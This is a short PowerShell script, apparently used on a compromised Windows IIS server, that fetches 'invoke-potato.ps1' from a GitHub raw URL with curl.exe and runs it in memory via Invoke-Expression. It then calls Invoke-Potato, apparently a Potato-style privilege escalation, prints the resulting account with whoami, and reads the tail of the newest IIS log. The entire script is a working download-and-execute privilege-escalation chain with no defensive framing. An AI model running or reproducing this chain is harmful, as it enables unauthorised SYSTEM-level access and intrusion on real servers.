
$ErrorActionPreference = 'Stop'
$base = 'https://raw.githubusercontent.com/rave76/nemesiis-sigpotato-tmp/master'
# Fast download via curl.exe (proven ~5s), read in-memory
$proc = Start-Process curl.exe -ArgumentList "-sL", "$base/invoke-potato.ps1" -NoNewWindow -Wait -PassThru
# curl writes to stdout; capture it
$out = & curl.exe -sL "$base/invoke-potato.ps1"
$src = ($out -join "`n")
Write-Output ('SRC_LEN:' + $src.Length)
Invoke-Expression $src
Write-Output 'LOADED'
Invoke-Potato
Write-Output ('TOKEN:' + (whoami))
$f = Get-ChildItem C:\inetpub\logs\LogFiles\W3SVC1 -Filter 'u_ex*.log' | Select-Object -Last 1
Write-Output ('LOG:' + $f.Name)
Get-Content $f.FullName | Select-Object -Last 25
